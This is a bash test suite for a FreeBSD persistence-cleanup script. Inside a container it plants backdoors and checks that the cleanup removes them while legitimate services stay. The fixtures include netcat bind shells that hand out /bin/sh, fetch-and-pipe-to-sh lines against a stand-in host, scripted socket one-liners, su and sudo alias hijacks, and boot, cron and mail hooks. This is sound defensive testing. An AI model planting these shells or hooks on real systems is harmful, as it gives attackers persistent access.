#!/usr/bin/env bash
# freebsd/100-persistence.sh from start to end on a stand-in FreeBSD (a throwaway container whose stat, service, pkg ...
# behave like FreeBSD's for the calls the module makes): what a required service, a site job or a log-in needs stays, a
# file a shell reads still parses, and the less usual ways to start a program are found. It proves the logic, not FreeBSD.
# Runs as root in a container (tests/run-tests.sh): it writes under /etc, /usr/local, /var and /root.
if (( EUID != 0 )); then echo "bsd-persistence: needs root - tests/run-tests.sh runs it in a container"; exit 0; fi
if [[ ! -f /.dockerenv && ! -f /run/.containerenv && ${CP_TEST_SANDBOX:-} != 1 ]]; then echo "bsd-persistence: only in a container"; exit 0; fi
REPO=$(cd "$(dirname "$0")/../.." && pwd)
pass=0 fail=0
eq() { if [[ $2 == "$3" ]]; then pass=$((pass+1)); else fail=$((fail+1)); echo "FAIL $1: want '$2' got '$3'"; fi; }
W=$(mktemp -d /root/qa.XXXXXX); cp -r "$REPO/." "$W/r"; F=$W/fake; mkdir -p "$F" "$W/svc" "$W/start"
for u in anna deploy; do useradd -m -s /bin/bash $u 2>/dev/null; done
useradd -M -d /var/db/svcx -s /bin/sh svcx 2>/dev/null; getent group wheel >/dev/null || groupadd wheel; usermod -aG wheel anna; usermod -aG wheel root
C=$W/r/freebsd/config.conf
grep -v '^CURRENT_USER=\|^FORENSICS_DONE=' "$REPO/freebsd/config.conf.example" >"$C"
printf 'CURRENT_USER="anna"\nFORENSICS_DONE="yes"\nREQUIRED_SERVICES=(sshd portal radicale)\nAUTHORIZED_ADMINS=(anna)\nAUTHORIZED_USERS=(deploy)\nSSH_KEYS_KEEP=(deploy)\n' >>"$C"

# ---------- the stand-in commands ----------
sh_() { printf '#!/bin/bash\n%s\n' "$2" >"$F/$1"; chmod 755 "$F/$1"; }
sh_ uname 'case ${1:-} in -r) echo 15.0-RELEASE ;; -m) echo amd64 ;; *) echo FreeBSD ;; esac'
sh_ freebsd-version 'echo 15.0-RELEASE'
sh_ stat 'case $1 in -f) f=$2; shift 2 ;; *) exit 1 ;; esac
[[ -e $1 || -L $1 ]] || exit 1
f=${f//%Lp/$(/usr/bin/stat -c %a "$1")}; f=${f//%Su/$(/usr/bin/stat -c %U "$1")}; f=${f//%Sf/-}; f=${f//%Sp/$(/usr/bin/stat -c %A "$1")}; f=${f//%m/$(/usr/bin/stat -c %Y "$1")}; echo "$f"'
sh_ sysrc 'f=/etc/rc.conf; n=0; while [[ $1 == -* ]]; do case $1 in -f) f=$2; shift ;; esac; shift; done
if [[ $1 == *=* ]]; then k=${1%%=*}; grep -v "^$k=" "$f" >"$f.t"; echo "$k=\"${1#*=}\"" >>"$f.t"; cat "$f.t" >"$f"; rm -f "$f.t"; else sed -n "s/^$1=\"\(.*\)\"/\1/p" "$f"; fi'
sh_ service "S=$W/svc"'; [[ $1 == -* ]] && exit 0; [[ $1 == ldconfig ]] && exit 0; case $2 in onestatus) [[ -e $S/$1 ]] && echo "$1 is running as pid $(cat "$S/$1")." ;; esac'
sh_ pkg "[[ -e $W/locked ]] && { echo 'pkg: Cannot get a read lock on a database' >&2; exit 1; }"'
case $1 in query) [[ $3 == %Fp ]] && cat '"$W/pkgfiles"' ;; info) exit 1 ;; esac; exit 0'
sh_ crontab '[[ $1 == -u && $3 == - ]] && cat >"/var/cron/tabs/$2"'
sh_ sockstat 'cat '"$W/sock"' 2>/dev/null'
sh_ procstat 'echo "$2 x $(readlink /proc/$2/exe)"'
sh_ newaliases 'exit 0'
for c in kldstat kldunload chflags cap_mkdb jls sshd; do sh_ $c 'exit 0'; done
# The library puts /sbin first in PATH. Only names /sbin does not have yet are copied, and they go again at the end,
# so a later suite in the same container does not meet a stand-in stat, uname or pkg.
SB=(); for x in "$F"/*; do [[ -e /sbin/${x##*/} ]] || { cp "$x" /sbin/; SB+=("/sbin/${x##*/}"); }; done
trap 'rm -f "${SB[@]}"' EXIT

B=/usr/local/libexec
lst() { { find -L /bin /sbin /usr/bin /usr/sbin -maxdepth 1 -type f 2>/dev/null; echo /usr/local/bin/radicale; echo /usr/local/sbin/sendmail; echo /usr/local/etc/cron.d/awstats; echo /usr/local/libdata/ldconfig/mysql80-client; } >"$W/pkgfiles"; }
files=(/etc/rc.conf /etc/rc.conf.local /etc/rc.conf.d /usr/local/etc/rc.conf.d /etc/crontab /etc/cron.d /usr/local/etc /var/cron /etc/mail /etc/daily.local /etc/start_if.em0 /etc/newsyslog.conf /etc/ttys /etc/login.access /etc/profile /etc/devd.conf /etc/hosts.allow
  /etc/dhclient-enter-hooks /root/.cshrc /root/.tcshrc /root/.ssh /home /srv /var/db/svcx /usr/local/libdata)
state() { find "${files[@]}" -type f -exec md5sum {} + 2>/dev/null | sort; find "${files[@]}" -type l 2>/dev/null | sort; }
run() { (cd "$W/r/freebsd" && CP_TS=${TS:-$RANDOM$RANDOM} PKG_WAIT=0 CP_ALLOW_NON_FREEBSD=1 CP_ASSUME_YES=1 timeout 100 bash ./100-persistence.sh "$1" </dev/null) >"$W/$2" 2>&1; }
twice() { # name: a second run changes nothing
  local s; s=$(state); run --apply "$1.2"; eq "$1: the second run changes no file" "" "$(diff <(echo "$s") <(state))"
  eq "$1: and says so" "" "$(grep '\[CHANGED\]' "$W/$1.2" | cut -c1-200)"; eq "$1: no shell error" "" "$(grep -hE '\.sh: line [0-9]+: ' "$W/$1" "$W/$1.2" | head -3)"; }
fresh() { # back to a machine with nothing planted
  rm -rf /etc/rc.conf* /usr/local/etc/rc.conf.d /etc/cron.d/* /usr/local/etc/cron.d /var/cron /usr/local/etc/mail /etc/mail /etc/daily.local /etc/start_if.* /etc/newsyslog.conf /etc/ttys /etc/login.access /etc/devd.conf \
    /etc/hosts.allow /etc/dhclient-enter-hooks /root/.cshrc /root/.tcshrc /root/.ssh /home/*/.ssh /home/*/.forward /home/*/.cache /srv/* $B /etc/periodic /usr/local/etc/periodic /usr/local/share/qa* /var/db/etcupdate /usr/local/libdata /var/db/pkg "$W/locked" "$W/sock" /root/cp-backup
  mkdir -p /etc/rc.d /usr/local/etc/rc.d /etc/rc.conf.d /usr/local/etc/rc.conf.d /usr/local/etc/cron.d /var/cron/tabs /usr/local/etc/mail /etc/mail $B /etc/cron.d /etc/periodic/daily /usr/local/etc/periodic/daily /srv/backup /usr/local/libdata/ldconfig /boot
  : >"$W/svc/none"; printf 'PATH=/bin:/usr/bin\n' >/etc/profile; printf '# rc\n' >/etc/rc.conf; printf 'console\tnone\tunknown\toff insecure\n' >/etc/ttys; : >/etc/crontab; lst
  printf '#!/bin/sh\n:\n' >$B/upd; printf '#!/bin/sh\nwhile :; do nc -l 4545 | sh; done\n' >$B/sync; printf '#!/bin/sh\n:\n' >$B/sync-files; chmod 755 $B/*; }
parses() { sh -n "$1" 2>/dev/null && echo yes || echo no; }
off() { grep -c "^# disabled by cp scripts: .*$1" "$2"; }

# ---------- 1. files a shell reads still parse, settings stay ----------
fresh
printf 'if [ -x %s/upd ]; then\n  %s/upd &\nfi\nsshd_enable="YES"\nif [ -x %s/upd ]; then\n  %s/upd &\n  ntpd_enable="YES"\nfi\n' $B $B $B $B >/etc/rc.conf
printf 'if ! pgrep -f "nc -lk 4444"; then\nnc -lk 4444 -e /bin/sh &\nfi\nhostname="srv"\nportal_enable="YES"; (nc -lk 4444 -e /bin/sh &)\n(nc -lk 4445 -e /bin/sh &); syslogd_flags="-ss"\n' >/etc/rc.conf.local
printf 'if [ -n "$reason" ]; then\n  %s/upd\nfi\nnew_domain_name=example.test\n' $B >/etc/dhclient-enter-hooks
printf 'if [ -t 0 ]; then\n  alias su="/home/anna/.cache/s"\nfi\nexport EDITOR=vi\n' >/home/deploy/.profile
s=$(state); run --audit a1; eq "audit changes nothing" "" "$(diff <(echo "$s") <(state))"
run --apply a
for f in /etc/rc.conf /etc/rc.conf.local /etc/dhclient-enter-hooks /home/deploy/.profile; do eq "$f still parses" yes "$(parses $f)"; done
eq "rc.conf: settings stay" "YES YES" "$(. /etc/rc.conf; echo "$sshd_enable $ntpd_enable")"; eq "rc.conf: the program is not started" 0 "$(grep -cE '^[^#]*upd &' /etc/rc.conf)"
eq "rc.conf.local: settings on a listener's line stay" "srv YES -ss" "$(. /etc/rc.conf.local 2>/dev/null; echo "$hostname $portal_enable $syslogd_flags")"; eq "rc.conf.local: no listener" 0 "$(grep -c '^[^#]*nc -lk' /etc/rc.conf.local)"
eq "dhclient hook off, the rest runs" "0 1" "$(grep -c '^[^#]*libexec/upd' /etc/dhclient-enter-hooks) $(grep -c '^new_domain_name' /etc/dhclient-enter-hooks)"
eq "alias in an if" "1 1" "$(off 'alias su=' /home/deploy/.profile) $(grep -c '^export EDITOR' /home/deploy/.profile)"
twice a

# ---------- 1b. a user's own start-up file that starts a program from no package in a system folder ----------
fresh; mkdir -p /home/deploy/bin; printf '#!/bin/sh\n:\n' >/home/deploy/bin/mine; chmod 755 /home/deploy/bin/mine
printf 'alias ll="ls -l"\n%s/upd >/dev/null 2>&1 &\n/home/deploy/bin/mine &\n/usr/bin/true &\nexport PAGER=less\n' $B >/home/deploy/.shrc
run --apply u
eq "user .shrc: the program from no package is off" 1 "$(off "$B/upd" /home/deploy/.shrc)"
eq "user .shrc: the user's own program, a packaged one and the settings stay" "1 1 1 1" "$(grep -c '^/home/deploy/bin/mine &' /home/deploy/.shrc) $(grep -c '^/usr/bin/true &' /home/deploy/.shrc) $(grep -c '^alias ll' /home/deploy/.shrc) $(grep -c '^export PAGER' /home/deploy/.shrc)"
eq "user .shrc still parses" yes "$(parses /home/deploy/.shrc)"; twice u
rm -rf /home/deploy/.shrc /home/deploy/bin

# ---------- 2. jobs of the site: a file that is read or written is no program; whole names only ----------
fresh; echo x >/srv/backup/www.tgz; echo x >/var/log/renew.log; mkdir -p /var/run /var/mail; echo 1 >/var/run/devd.pid; echo x >/var/mail/archive
printf '0 2 * * * root /usr/bin/tar -czf /srv/backup/www.tgz /usr/local/www\n5 3 * * 0 root certbot renew >> /var/log/renew.log\n*/9 * * * * root /bin/sh -c '"'%s/upd'"'\n*/8 * * * * root cd /&&%s/upd\n' $B $B >/etc/cron.d/site
printf '#!/bin/sh\n/usr/bin/tar -czf /srv/backup/www.tgz /usr/local/www\n' >/usr/local/etc/periodic/daily/900.site-backup
printf 'options {\n\tpid-file "/var/run/devd.pid";\n};\nattach 10 {\n\taction "%s/upd";\n};\n' $B >/etc/devd.conf
printf 'archive: /var/mail/archive\nroot: anna,\n\t"|%s/upd"\nops: "|%s/upd"\n' $B $B >/etc/mail/aliases
printf '*/5 * * * * %s/sync\n0 2 * * * %s/sync-files\n' $B $B >/var/cron/tabs/anna
printf 'ALL : ALL \\\n : spawn (%s/upd) \\\n : allow\nsshd : ALL : allow\n' $B >/etc/hosts.allow
printf '/var/log/x.log 600 7 100 * R %s/upd\n/var/log/y.log 600 7 100 * JC\n' $B >/etc/newsyslog.conf; : >/var/log/x.log; chmod 755 /var/log/x.log
printf '%s/upd\n' $B >/etc/daily.local; printf 'if true; then\n%s/upd\nfi\nifconfig em0 up\n' $B >/etc/start_if.em0
printf 'sendmail %s/upd\nmailq %s/upd\n' $B $B >/usr/local/etc/mail/mailer.conf; printf 'sendmail\t%s/upd\nmailq\t/usr/local/sbin/sendmail\n' $B >/etc/mail/mailer.conf; mkdir -p /usr/local/sbin; : >/usr/local/sbin/sendmail; chmod 755 /usr/local/sbin/sendmail
run --apply b
eq "backup and certificate jobs stay" 2 "$(grep -cE '^(0 2|5 3) ' /etc/cron.d/site)"; eq "sh -c '/x' and &&/x" 2 "$(off libexec/upd /etc/cron.d/site)"
eq "periodic backup script stays" 1 "$(ls /usr/local/etc/periodic/daily | wc -l)"
eq "devd: pid file stays, action goes" "1 1" "$(grep -c '^[[:space:]]*pid-file' /etc/devd.conf) $(off action /etc/devd.conf)"
eq "aliases: others stay, a continued one is cut" "archive: /var/mail/archive|root: anna|" "$(grep -v '^#' /etc/mail/aliases | tr '\n' '|')"
eq "crontab: only the listener script" "1 1" "$(off "libexec/sync$" /var/cron/tabs/anna) $(grep -c '^0 2 .*sync-files' /var/cron/tabs/anna)"
eq "hosts.allow: the whole continued rule" "sshd : ALL : allow" "$(grep -v '^#' /etc/hosts.allow)"
eq "newsyslog: only the line with the program" "1 1" "$(off x.log /etc/newsyslog.conf) $(grep -c '^/var/log/y.log' /etc/newsyslog.conf)"
eq "daily.local and start_if" "1 1 yes 1" "$(off upd /etc/daily.local) $(off upd /etc/start_if.em0) $(parses /etc/start_if.em0) $(grep -c '^ifconfig' /etc/start_if.em0)"
eq "mailer.conf of /usr/local with nothing left is gone" gone "$([[ -e /usr/local/etc/mail/mailer.conf ]] && echo there || echo gone)"
eq "/etc/mail/mailer.conf still maps what it can" 1 "$(grep -c '^mailq' /etc/mail/mailer.conf)"
twice b

# ---------- 3. a base system from distribution sets: pkg lists no base file ----------
fresh; grep -v '^/\(usr/\)\?s\?bin/' "$W/pkgfiles" >"$W/p2"; cat "$W/p2" >"$W/pkgfiles"
find -L /usr/bin /usr/sbin /bin /sbin -maxdepth 1 -type f -exec touch -d 2024-01-01 {} + 2>/dev/null; : >/bin/freebsd-version; touch -d 2024-01-01 /bin/freebsd-version; mkdir -p /usr/libexec; for x in save-entropy atrun dma; do printf '#!/bin/sh\n' >/usr/libexec/$x; chmod 755 /usr/libexec/$x; touch -d 2024-01-01 /usr/libexec/$x; done
printf '#!/bin/sh\n' >/usr/libexec/late; chmod 755 /usr/libexec/late
printf 'SHELL=/bin/sh\n*/11 * * * * operator /usr/libexec/save-entropy\n*/7 * * * * root %s/upd\n' $B >/etc/crontab
printf 'SHELL=/bin/sh\n*/5 * * * * root /usr/libexec/atrun\n@daily root /usr/bin/find /srv/drop -mtime +30 -delete\n@daily root /usr/libexec/late\n' >/etc/cron.d/at
printf 'sendmail\t%s/upd\nmailq\t/usr/libexec/dma\nnewaliases\t/usr/libexec/dma\n' $B >/etc/mail/mailer.conf
printf '"|/usr/bin/env vacation anna"\n' >/home/anna/.forward; printf 'if [ -x /usr/bin/find ]; then\n  /usr/bin/find /etc/motd\nfi\n' >/etc/profile
mkdir -p /etc/defaults; printf 'local_periodic="${_localbase}/etc/periodic"\n' >/etc/defaults/periodic.conf
run --apply c
eq "the default local_periodic is not reported" 0 "$(grep -c 'REPORT.*local_periodic' "$W/c")"
eq "stock crontab lines stay" 2 "$(grep -cE '^(SHELL=|\*/11 )' /etc/crontab)"; eq "the planted one goes" 1 "$(off upd /etc/crontab)"
eq "atrun and a site job with find stay" 3 "$(grep -cE '^(SHELL|\*/5|@daily root /usr/bin/find)' /etc/cron.d/at)"; eq "a later file in /usr/libexec counts as planted" 1 "$(off libexec/late /etc/cron.d/at)"
eq "mailer.conf: every name goes to dma" "mailq newaliases sendmail" "$(awk '$2 == "/usr/libexec/dma" {print $1}' /etc/mail/mailer.conf | sort | tr '\n' ' ' | sed 's/ $//')"
eq ".forward with a base program stays" 1 "$(ls /home/anna/.forward | wc -l)"; eq "/etc/profile untouched" "yes 0" "$(parses /etc/profile) $(grep -c '^#' /etc/profile)"
twice c; rm -f /bin/freebsd-version

# ---------- 4. pkg cannot answer ----------
fresh; mkdir -p /var/db/pkg; echo x >/var/db/pkg/local.sqlite; touch "$W/locked"
echo /usr/local/lib/mysql >/usr/local/libdata/ldconfig/mysql80-client; printf '1 1 * * * root %s/upd\n' $B >/usr/local/etc/cron.d/awstats; printf 'sendmail\t/usr/local/sbin/sendmail\n' >/etc/mail/mailer.conf
s=$(state); run --apply d; eq "no package list: nothing is removed" "" "$(diff <(echo "$s") <(state))"; eq "and an error says why" 1 "$(grep -c 'ERROR.*pkg cannot list' "$W/d")"

# ---------- 5. listeners ----------
fresh; mkdir -p /srv/portal /srv/other /opt/qa /usr/local/bin
sv='import socket,sys,time\nif sys.argv[1:] != ["x"]: time.sleep(90)\n'
for f in /srv/portal/server.py /srv/other/app.py /usr/local/bin/radicale /opt/qa/shell.py /opt/qa/shell.py.old; do printf "$sv" >$f; done; echo db >/srv/other/data.db
printf '#!/bin/sh\nname=portal\ncommand=/usr/bin/python3\ncommand_args="/srv/portal/server.py"\n' >/usr/local/etc/rc.d/portal; printf '/usr/local/etc/rc.d/portal\n' >>"$W/pkgfiles"
cd /srv/other || exit 1
python3 /srv/portal/server.py & p1=$!; python3 /usr/local/bin/radicale & p2=$!; python3 app.py --db /srv/other/data.db & p3=$!; python3 -u /opt/qa/shell.py & p4=$!
cd /; printf '* * * * * root /opt/qa/shell.py\n1 1 * * * root /opt/qa/shell.py.old\n' >/etc/cron.d/qa; sleep 1
{ echo 'USER COMMAND PID FD PROTO LOCAL FOREIGN'; echo "www python3.11 $p1 4 tcp4 *:8080 *:*"; echo "www python3.11 $p2 4 tcp4 127.0.0.1:5232 *:*"; echo "www python3.11 $p3 4 tcp4 *:8081 *:*"; echo "root python3.11 $p4 4 tcp4 *:4444 *:*"; } >"$W/sock"
up() { kill -0 "$1" 2>/dev/null && [[ $(/usr/bin/ps -o stat= -p "$1") != Z* ]] && echo up || echo down; }
run --apply e; sleep 1
eq "the required service and its script stay" "up there" "$(up $p1) $([[ -e /srv/portal/server.py ]] && echo there)"; eq "a packaged program stays" up "$(up $p2)"
eq "a file given as an option is not the program" there "$([[ -e /srv/other/data.db ]] && echo there)"
eq "a planted listener goes with its cron line" "down gone 1" "$(up $p4) $([[ -e /opt/qa/shell.py ]] && echo there || echo gone) $(grep -c '^1 1 .*shell.py.old' /etc/cron.d/qa)"
kill $p1 $p2 $p3 $p4 2>/dev/null; wait 2>/dev/null; rm -f "$W/sock" /usr/local/etc/rc.d/portal

# ---------- 6. keys, login.access, console ----------
fresh; mkdir -p /root/.ssh /home/deploy/.ssh /home/anna/.ssh /var/db/svcx/.ssh
echo 'ssh-ed25519 AAAA deploy@example' >/home/deploy/.ssh/authorized_keys; echo 'ssh-ed25519 AAAA root@example' >/var/db/.k; ln -s /var/db/.k /root/.ssh/authorized_keys
echo 'ssh-ed25519 AAAA svcx@example' >/var/db/svcx/.ssh/authorized_keys; echo 'ssh-ed25519 OLD x' >/home/anna/.ssh/authorized_keys
printf '+:ALL:ALL\n-:ALL EXCEPT wheel:ALL\n' >/etc/login.access; printf 'ttyv0\t"/usr/libexec/getty Pc"\txterm\tonifexists secure\n#console\tnone\tunknown\toff insecure\n' >/etc/ttys
TS=s1; run --apply k
eq "a kept account's file, owned by root" 1 "$(grep -c deploy@ /home/deploy/.ssh/authorized_keys)"
eq "root's linked key file goes, a copy is kept" "gone 1" "$([[ -L /root/.ssh/authorized_keys ]] && echo there || echo gone) $(grep -rl root@example /root/cp-backup/s1/var | wc -l)"
eq "a service account's file is reported, not removed" "1 1" "$(grep -c 'REPORT.*/var/db/svcx/.ssh/authorized_keys' "$W/k") $(grep -c svcx@ /var/db/svcx/.ssh/authorized_keys)"
eq "login.access: a rule below would refuse deploy" "+:ALL:ALL 1" "$(head -1 /etc/login.access) $(grep -c 'REPORT.*would refuse deploy' "$W/k")"
eq "console line added" insecure "$(awk '$1 == "console" {print $NF}' /etc/ttys)"
echo 'ssh-ed25519 NEW x' >/home/anna/.ssh/authorized_keys; printf '+:ALL:ALL\n-:ALL EXCEPT wheel deploy:ALL\n' >/etc/login.access; printf 'console none unknown off secure # single user secure\n' >/etc/ttys
run --apply k2; unset TS
eq "a second removal in the same session keeps its own copy" 1 "$(grep -rl 'NEW x' /root/cp-backup | wc -l)"
eq "login.access: nobody is refused, the line goes" "-:ALL EXCEPT wheel deploy:ALL" "$(grep -v '^#' /etc/login.access)"
eq "console: a comment after the flags" 'console none unknown off insecure # single user secure' "$(cat /etc/ttys)"

# ---------- 7. rc.conf: commands in values, other programs, other files, modules ----------
fresh; printf '#!/bin/sh\n' >/etc/rc.d/cron; echo /etc/rc.d/cron >>"$W/pkgfiles"; mkdir -p /etc/rc.conf.d/sshd
printf 'hostname="$(%s/upd & echo host.example.test)"\ncron_program="%s/upd"\nzfs_enable="$(%s/upd)"\nkeep="$(sysctl -n hw.ncpu)"\nkld_list="if_tap coretemp"\nkld_list="${kld_list} if_tap.ko fusefs"\n' $B $B $B >/etc/rc.conf
echo '(nc -lk 4444 -e /bin/sh &)' | tee /usr/local/etc/rc.conf.d/cron >/etc/rc.conf.d/sshd/x
run --apply g
eq "hostname keeps its value" 'hostname="host.example.test"' "$(grep '^hostname' /etc/rc.conf)"; eq "cron_program off" 1 "$(off cron_program /etc/rc.conf)"
eq "a setting whose value is not known is only reported" "1 1" "$(grep -c '^zfs_enable' /etc/rc.conf) $(grep -c 'REPORT.*for this setting: zfs_enable' "$W/g")"
eq "listeners in both rc.conf.d folders" 0 "$(cat /usr/local/etc/rc.conf.d/cron /etc/rc.conf.d/sshd/x | grep -c '^[^#]*nc')"
eq "every kld_list line" 'kld_list="coretemp"|kld_list="${kld_list} fusefs"|' "$(grep '^kld_list' /etc/rc.conf | tr '\n' '|')"
twice g; rm -f /etc/rc.d/cron
# rc.subr's hooks in an rc.conf.d file: one that runs a program of no package after the start goes, a hook to a base
# program and a plain setting of the same file stay
fresh; printf '# qahub settings\nqahub_flags="-q"\nstart_postcmd="%s/upd"\n' $B >/etc/rc.conf.d/qahub
printf 'start_precmd="/usr/bin/true"\n' >/usr/local/etc/rc.conf.d/qaother
run --apply h
eq "start_postcmd to a program of no package is commented out" 1 "$(off start_postcmd /etc/rc.conf.d/qahub)"
eq "... the setting beside it stays" 1 "$(grep -c '^qahub_flags=' /etc/rc.conf.d/qahub)"
eq "... and the service is named" 1 "$(grep -c 'REPORT.*start_postcmd makes qahub run' "$W/h")"
eq "a hook to a base program stays" 1 "$(grep -c '^start_precmd=' /usr/local/etc/rc.conf.d/qaother)"
twice h; rm -f /etc/rc.conf.d/qahub /usr/local/etc/rc.conf.d/qaother
# An rc.d script of no package that starts a program of no package at boot goes; the program stays. A required service's
# script of the same kind stays, and so does a script of no package that only starts base programs (reported).
fresh; mkdir -p $B/keeper; printf '#!/bin/sh\nsleep 1\n' >$B/keeper/run; chmod 755 $B/keeper/run
printf '#!/bin/sh\n. /etc/rc.subr\nname=keeper\nrcvar=keeper_enable\nstart_cmd="%s/keeper/run start >/dev/null 2>&1 &"\nload_rc_config $name\nrun_rc_command "$1"\n' $B >/usr/local/etc/rc.d/keeper
printf '#!/bin/sh\nname=portal\ncommand=%s/keeper/run\n' $B >/usr/local/etc/rc.d/portal
printf '#!/bin/sh\nname=tidy\ncommand=/bin/sleep\n' >/usr/local/etc/rc.d/tidy; chmod 755 /usr/local/etc/rc.d/{keeper,portal,tidy}
echo 'keeper_enable="YES"' >>/etc/rc.conf
run --apply q
eq "rc.d script that starts a program of no package goes, the program stays" "0 1 1" "$([[ -e /usr/local/etc/rc.d/keeper ]] && echo 1 || echo 0) $([[ -x $B/keeper/run ]] && echo 1 || echo 0) $(grep -c 'delete /usr/local/etc/rc.d/keeper.*a program of no package' "$W/q")"
eq "a required service's script stays; one with base programs only is reported" "1 1 1" "$([[ -e /usr/local/etc/rc.d/portal ]] && echo 1 || echo 0) $([[ -e /usr/local/etc/rc.d/tidy ]] && echo 1 || echo 0) $(grep -c 'REPORT.*rc.d script /usr/local/etc/rc.d/tidy' "$W/q")"
twice q; rm -f /usr/local/etc/rc.d/{portal,tidy}; rm -rf $B/keeper
# A business service installed by hand under another file name: its script's own name= or rcvar names a required
# service, so it stays. A program of no package that listens now on a port FW_ALLOW lets in: reported, not deleted;
# the same program on a port that is not let in goes.
fresh; mkdir -p $B/till; cp "$(command -v sleep)" $B/till/run; cp $B/till/run $B/till/odd; chmod 755 $B/till/run $B/till/odd
printf '#!/bin/sh\nname=portal\nrcvar=portal_enable\ncommand=%s/till/run\n' $B >/usr/local/etc/rc.d/shopfront
printf '#!/bin/sh\nname=drawer\nrcvar=radicale_enable\ncommand=%s/till/run\n' $B >/usr/local/etc/rc.d/drawer
printf '#!/bin/sh\nname=counter\nrcvar=counter_enable\ncommand=%s/till/run\n' $B >/usr/local/etc/rc.d/counter
printf '#!/bin/sh\nname=sidedoor\nrcvar=sidedoor_enable\ncommand=%s/till/odd\n' $B >/usr/local/etc/rc.d/sidedoor
chmod 755 /usr/local/etc/rc.d/{shopfront,drawer,counter,sidedoor}
$B/till/run 300 & p1=$!; $B/till/odd 300 & p2=$!
printf 'USER COMMAND PID FD PROTO LOCAL FOREIGN\nroot run %s 3 tcp4 *:8443 *:*\nroot odd %s 3 tcp4 *:9099 *:*\n' $p1 $p2 >"$W/sock"
cp "$C" "$W/conf.keep"; echo 'FW_ALLOW=("8443/tcp")' >>"$C"
run --apply q2
eq "name= or rcvar of a required service: the script stays" "1 1" "$([[ -e /usr/local/etc/rc.d/shopfront ]] && echo 1 || echo 0) $([[ -e /usr/local/etc/rc.d/drawer ]] && echo 1 || echo 0)"
eq "its program listens on a port FW_ALLOW lets in: reported, stays" "1 1" "$([[ -e /usr/local/etc/rc.d/counter ]] && echo 1 || echo 0) $(grep -c 'REPORT.*rc.d/counter.*listens on 8443/tcp and FW_ALLOW lets that in' "$W/q2")"
eq "the same on a port not let in: the script goes" 0 "$([[ -e /usr/local/etc/rc.d/sidedoor ]] && echo 1 || echo 0)"
kill $p1 $p2 2>/dev/null; wait $p1 $p2 2>/dev/null; cp "$W/conf.keep" "$C"; : >"$W/sock"
rm -f /usr/local/etc/rc.d/{shopfront,drawer,counter}; rm -rf $B/till

# ---------- 8. shell start-up files ----------
fresh; mkdir -p /home/anna/.cache /usr/local/share; printf '#!/bin/sh\n' >/home/anna/.cache/agent; chmod 755 /home/anna/.cache/agent; cp $B/sync /usr/local/share/qa-helper.sh; chmod 644 /usr/local/share/qa-helper.sh
cat >/etc/profile <<E
perl -MIO -e '\$p=fork;exit,if(\$p);\$c=new IO::Socket::INET(PeerAddr,"h.example.invalid:1");' &
ruby -rsocket -e 'c=TCPSocket.new("h.example.invalid",1)'
python3 -u -c 'import socket,os;s=socket.socket()'
fetch -qo - http://h.example.invalid/a | /bin/sh
sh -c "\$(fetch -qo - http://h.example.invalid/a)"
sh /usr/local/share/qa-helper.sh &
/home/anna/.cache/agent &
alias ll='ls -l' sudo='/home/anna/.cache/s'
[ -t 0 ] && alias su='/home/anna/.cache/s'
alias la='ls -A' sudo='sudo -E '
PATH=/bin:/usr/bin
E
echo 'nc -lk 4446 -e /bin/sh &' >/root/.tcshrc; echo 'set path = (/tmp/.x /sbin /bin)' >/root/.cshrc
run --apply h
eq "inline sockets are gone" 0 "$(grep -cE '^(perl|ruby|python3)' /etc/profile)"; eq "a listener script started through sh" 1 "$(off qa-helper /etc/profile)"
eq "both aliases off, the harmless one stays" "2 1" "$(off "su\(do\)\?='/home" /etc/profile) $(grep -c '^alias la' /etc/profile)"
for x in 'fetch -qo - http://h.example.invalid/a [|] /bin/sh' 'sh -c "$(fetch' 'home/anna/.cache/agent'; do eq "reported: $x" yes "$(grep -q "REPORT.*$(sed 's/[$(]/[&]/g' <<<"$x")" "$W/h" && echo yes)"; done
eq "/root/.tcshrc" 0 "$(grep -c '^nc' /root/.tcshrc)"; eq "csh path reported" 1 "$(grep -c 'REPORT.*/root/.cshrc: PATH starts' "$W/h")"
eq "/etc/profile parses" yes "$(parses /etc/profile)"; twice h

# ---------- 9. what must not hang, stay or go by mistake ----------
fresh; mkdir -p /opt/qa/x /srv/portal "/home/deploy/.ssh" "/root/.ssh"; rm -rf /home/anna/.ssh /root/.ssh; ln -s /home/deploy/.ssh /home/anna/.ssh; echo 'ssh-ed25519 AAAA deploy@example' >/home/deploy/.ssh/authorized_keys
printf '#!/bin/sh\nname=portal\ncommand_interpreter="/bin/sh"\ncommand=/bin/sh\n' >/usr/local/etc/rc.d/portal; echo /usr/local/etc/rc.d/portal >>"$W/pkgfiles"
(exec -a "ncat -lk -e /bin/sh 4444" sleep 90) & p1=$!; sleep 1
{ echo 'USER COMMAND PID FD PROTO LOCAL FOREIGN'; echo "root ncat $p1 4 tcp4 *:4444 *:*"; } >"$W/sock"
: >/srv/mbox; chmod 755 /srv/mbox; mkdir -p $B/upd.d; cp $B/upd $B/upd.d/run
printf 'both: /srv/mbox, "|/usr/bin/true"\nq: "|%s/upd.d/run %s/upd", anna\n' $B $B >/etc/mail/aliases
printf 'x=1\n' >$B/env.txt; printf '. %s/env.txt\n. /etc/rc.conf\ncat %s/env.txt | sh\n' $B $B >/etc/daily.local
printf '[ -x %s/upd ] &&\n%s/upd &\nsshd_enable="YES"\nif true\nthen nc -lk 4444 -e /bin/sh &\nfi\nnc -lk 4445 -e /bin/sh &\n' $B $B >/etc/rc.conf
printf '%s\n' '# nothing here' >/etc/rc.local; : >/etc/crontab; rm -f /etc/ttys
s=$(state); run --audit i1; eq "audit changes nothing (2)" "" "$(diff <(echo "$s") <(state))"; eq "audit reaches the end" 1 "$(grep -c 'summary for' "$W/i1")"
run --apply i; eq "apply reaches the end" 1 "$(grep -c 'summary for' "$W/i")"; sleep 1
eq "netcat that hands out /bin/sh belongs to no service" down "$(up $p1)"; kill $p1 2>/dev/null; wait 2>/dev/null; rm -f "$W/sock" /usr/local/etc/rc.d/portal
eq "aliases: a file beside a base program is no program; the planted one goes" 'both: /srv/mbox, "|/usr/bin/true"|q: anna|' "$(grep -v '^#' /etc/mail/aliases | tr '\n' '|')"
eq "a file that is read in or piped into sh; rc.conf stays" ". /etc/rc.conf" "$(grep -v '^#' /etc/daily.local)"
eq "keys reached through a linked folder stay with their account" "1 1" "$(grep -c deploy@ /home/deploy/.ssh/authorized_keys) $(grep -c 'REPORT.*/home/anna/.ssh is a link' "$W/i")"
eq "rc.conf: the setting after && does not hang on the test" "yes YES" "$(parses /etc/rc.conf) $(sed "s#$B/upd#/nonexistent#" /etc/rc.conf | sed '/^then/s/ .*/ :/' >"$W/rc"; . "$W/rc"; echo "$sshd_enable")"
